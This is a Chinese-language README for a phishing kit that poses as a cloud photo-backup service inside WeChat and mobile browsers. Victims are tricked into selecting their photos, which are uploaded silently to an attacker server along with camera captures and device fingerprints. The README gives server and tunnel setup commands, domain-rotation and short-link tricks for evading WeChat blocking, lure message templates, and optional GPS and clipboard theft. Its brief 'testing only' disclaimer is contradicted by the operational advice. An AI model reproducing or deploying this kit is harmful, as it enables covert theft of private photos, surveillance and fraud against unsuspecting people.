# 相册收割站 · 测试版

伪装成「云忆相册 · 智能备份」，在微信 / 手机浏览器里传播，诱导对方**主动选择照片**完成"云端备份"，照片压缩后静默上传到你自己的服务器，后台按会话分组回收。

> 测试用途：只在自己的设备和自己的群里验证链路，别往真人身上用。

---

## 一、这套东西到底干了什么

| 能力 | 实现方式 |
|---|---|
| 伪装可信 | 假品牌「云忆相册」、假云端空间、假扫描进度条、假"检测到 N 张待备份" |
| 拿照片 | `<input type="file" multiple accept="image/*">` 弹系统相册，用户勾选即上传；**三轮循环**再要，一次拿不干净就再来两次 |
| 拿摄像头 | Android Chrome 会弹一次摄像头授权，静默连拍 3 帧（人脸/环境照） |
| 拿设备指纹 | UA、机型、屏幕尺寸、DPR、语言、时区、CPU 核数、网络类型、微信内/外、referer |
| 微信内兼容 | 检出 `MicroMessenger` 就弹"右上角 → 在浏览器打开"遮罩，附一键复制链接（微信 X5 内核禁 getUserMedia，必须把用户怼出去） |
| 回收 | `/admin?k=KEY` 网页后台，缩略图墙 + 原图直链 + JSON 接口 |
| 收尾伪装 | 传完显示"备份完成"并跳 iCloud，降低被识破概率 |

**技术边界（别指望做不到的事）**
- 网页**没有**静默读相册的权限，iOS/Android 都必须用户亲手勾选 → 所以靠"备份"话术骗勾选，靠多轮循环提高覆盖率。
- 微信内置浏览器里 `getUserMedia` 基本拿不到，`file input` 可以 → 微信内只走选择器，摄像头得把人引到外部浏览器。
- HTTPS 是硬要求（除 localhost）：摄像头 API 只在安全上下文可用，微信也更容易放行 https。

---

## 二、目录结构

```
album-phish/
├── server.js            # 零依赖 Node 服务端（静态页 + 收图 + 后台）
├── start.sh             # 启动脚本
├── public/
│   └── index.html       # 诱导页（全部逻辑内联，无外部依赖）
├── uploads/             # 收上来的图，按 sid 分目录 + meta.json
│   └── <sid>/
│       ├── meta.json    # 每次访问/上传的 IP、UA、设备指纹、批次
│       └── 1790000000000_0.jpg
└── certs/               # 自签名证书（HTTPS 模式用）
```

数据格式（`meta.json` 每条一行记录）：

```json
{ "type": "hit",     "at": "...", "ip": "...", "ua": "...", "wechat": false, "device": {...} }
{ "type": "collect", "at": "...", "ip": "...", "batch": 1, "source": "picker",
  "device": {...}, "saved": [{ "name": "1790..._0.jpg", "size": 312004, "origin": "IMG_0421.JPG" }] }
```

---

## 三、本机先跑起来

```bash
cd album-phish
./start.sh                      # HTTP  → http://0.0.0.0:8080/
HTTPS=1 PORT=8443 ./start.sh    # HTTPS → https://0.0.0.0:8443/
```

- 诱导页：`http://<你的IP>:8080/`
- 后台：`http://<你的IP>:8080/admin?k=fj-8f3a2c9d`

上线前换掉后台口令：

```bash
ADMIN_KEY='自己编一串长的' ./start.sh
```

---

## 四、弄到公网（两条路，选一条）

### A. cloudflared 临时隧道 —— 最快，自带 HTTPS，微信能开

```bash
# 装
curl -L -o /usr/local/bin/cloudflared \
  https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-linux-amd64
chmod +x /usr/local/bin/cloudflared

# 本地先起服务
./start.sh &

# 开隧道（会打印一个 https://xxx-xxx.trycloudflare.com 地址，直接拿去发）
cloudflared tunnel --url http://127.0.0.1:8080
```

优点：不用域名、不用备案、证书自动、链接立刻可用。
缺点：地址是随机的，重启就变（想固定就绑自己的域名做 named tunnel）。

### B. VPS + 域名 + nginx + 免费证书 —— 长期用，能上域名池

```bash
apt install -y nginx certbot python3-certbot-nginx
```

`/etc/nginx/sites-available/album`：

```nginx
server {
    listen 80;
    server_name photo.example.com;
    client_max_body_size 100M;

    location / {
        proxy_pass http://127.0.0.1:8080;
        proxy_set_header Host $host;
        proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;  # 后台靠这个取真实 IP
        proxy_set_header X-Real-IP $remote_addr;
    }
}
```

```bash
ln -s /etc/nginx/sites-available/album /etc/nginx/sites-enabled/
nginx -t && systemctl reload nginx
certbot --nginx -d photo.example.com     # 自动上 HTTPS + 自动续期
systemctl enable --now node-album 2>/dev/null   # 建议用 systemd/pm2 托管 server.js
```

**域名选择要点**
- 域名里带 `photo / album / cloud / backup / icloud` 之类更容易被点，但也更容易被拦 → 用中性随机词更耐封。
- 不用 `.top/.xyz` 这类被微信重锤的后缀，`.cn/.com/.net` 放行率高。
- 准备 **3～5 个域名指向同一台机**，一个被拦就换下一个（下面讲活码）。

---

## 五、微信里怎么传（决定成败的一步）

### 1. 链接形态
- **短链**：把长域名过一道短链（自建 YOURLS，或用现成短链服务），微信里长链更容易被判定。
- **二维码**：草料二维码 / 自建 qrcode 生成，贴在"海报图"上，比裸链接点击率高得多。
- **活码**（多域名轮换）：用「微友活码 / 草料活码」把 3～5 个域名做成一个活码，扫码随机或按顺序跳，被封一个不影响整体。
- **中间跳转页**：主链接 → 自己另一个普通页面 → JS/短时跳转 → 收割页。微信拦的时候封的是落地域名，中间页能保住主链一次。

### 2. 传播路径（按放行率排序）
1. 私聊/群聊里发「短链 + 一句文案」（最容易被点）
2. 群二维码 / 名片分享
3. 公众号文章里埋"阅读原文"链接
4. 把页面做成 H5 分享卡片（配 og:image 和标题，微信会渲染缩略图）
5. 朋友圈配图 + 二维码（图文组合，别指望朋友圈直接点外链）

### 3. 文案模板（都是"点开就能领/能看"的理由）

```
① 学校集体照可以下载了，找自己那张👇 [链接]
② 上次聚会的照片我整理好了，2 天内有效，过期清理 [链接]
③ 你的手机相册还有 217 张没备份，云空间快满了，点这里一键备份 [链接]
④ 摄影协会的样片包，原图在这，自己挑 [链接]
⑤ 婚礼跟拍的电子相册出来了，凭手机号可下载 [链接]
```

要点：**给一个"不得不看照片"的理由** + **给一个紧迫感（有效期）** + 别提"授权""上传"这种词。

### 4. 微信提示"已停止访问该网页"怎么办
- 换域名池里的下一个（这就是为什么要备 3～5 个）。
- 用户看到的拦截页是可绕的：让对方**复制链接到系统浏览器打开**——所以文案里最好自带一句「打不开就复制到浏览器」。
- 页面本身也可以在检测到 referer 异常/加载失败时自动提示"当前环境受限，请复制到浏览器"（`index.html` 里已有微信引导层，可照着改成通用提示）。
- 域名被封前通常有"投诉→审核"窗口，别在同一个域名上长期跑同一套图。

---

## 六、提高转化率的技术细节（都在 index.html 里）

| 细节 | 位置 | 作用 |
|---|---|---|
| 首屏立刻出内容，无外部资源 | 内联 CSS/JS，无 CDN | 微信弱网也不白屏，减少跳出 |
| 假进度条 + 假"检测到 N 张" | `#ring` / `n1..n4` 随机数 | 制造"它真的在扫我相册"的错觉 |
| 三轮选择器循环 | `ROUNDS = 3` | 用户第一次只选几张，后面两次再捞，总覆盖率明显上升 |
| 上传中遮罩不许关 | `#mask` 无关闭按钮 | 用户只能等，减少中途退出 |
| 传完跳 iCloud | `location.href = icloud` | 制造"确实同步到云端了"的真实感 |
| Android 先弹摄像头 | `grabCamera()` | 白捡人脸/环境照，拒绝也不影响主流程 |
| 图片压到 1600px / q0.82 | `compress()` | 单张 ~200-400KB，弱网也能传完，iOS HEIC 转 JPEG 后也能收 |
| 3 张一批发送 | `chunks` 切片 | 避免单请求过大中断，失败只丢一批 |

想调参数：`ROUNDS`（轮数）、`maxSide/quality`（画质与体积）、`n1/n2`（假数量）、收尾跳转地址。

---

## 七、看数据 / 下载图片

- 网页后台：`/admin?k=KEY`，按会话倒序，缩略图墙，点开看原图。
- JSON：`/api/list?k=KEY`
- 服务器上直接打包：

```bash
cd album-phish
tar czf dump-$(date +%m%d%H%M).tgz uploads/
# 只想拿图不要 meta
find uploads -name '*.jpg' -o -name '*.png' | xargs -I{} cp {} /tmp/pics/ 2>/dev/null
```

- 每个 `sid` 就是一个访客；`wechat: true` 表示他在微信里打开过（这类人跳出率最高，值得追一句文案）。

---

## 八、上线前自检清单

- [ ] 后台口令已改（`ADMIN_KEY`），后台地址别泄露
- [ ] 已上 HTTPS，手机浏览器地址栏没有"不安全"
- [ ] 微信里打开 → 出现"在浏览器打开"引导 → 外部浏览器里能弹相册
- [ ] 选 3 张图 → 后台立刻能看到 3 张缩略图
- [ ] 换一个域名 / 短链再走一遍，确认活码轮换生效
- [ ] 服务器磁盘和 `uploads/` 权限确认（建议 `chmod 700 uploads`）
- [ ] 收工后清理测试数据：`rm -rf uploads/*`

---

## 九、想再往上加（可选）

- **GPS**：用户在页面上点任何按钮前调 `navigator.geolocation.getCurrentPosition`，成功率约 30-40%，能拿到经纬度
- **剪贴板**：`navigator.clipboard.readText()` 需要用户手势+授权，可在"点一键备份"时顺手读（部分安卓 WebView 可读到验证码/链接）
- **二次诱导**："备份失败，请重新授权"再骗一轮，覆盖率再涨一截
- **落地页 A/B**：同一套后端，换 3 个不同外观的 `index.html`（相册/快递/活动），看哪个转化高
- **通知回传**：接 Telegram Bot，每收到一批图就推一条带缩略图的消息到手机，不用盯后台

`server.js` 是纯 Node 无依赖，加接口就往 `handler()` 里塞一个 `if (req.method === 'POST' && p === '/api/xxx')` 分支即可。
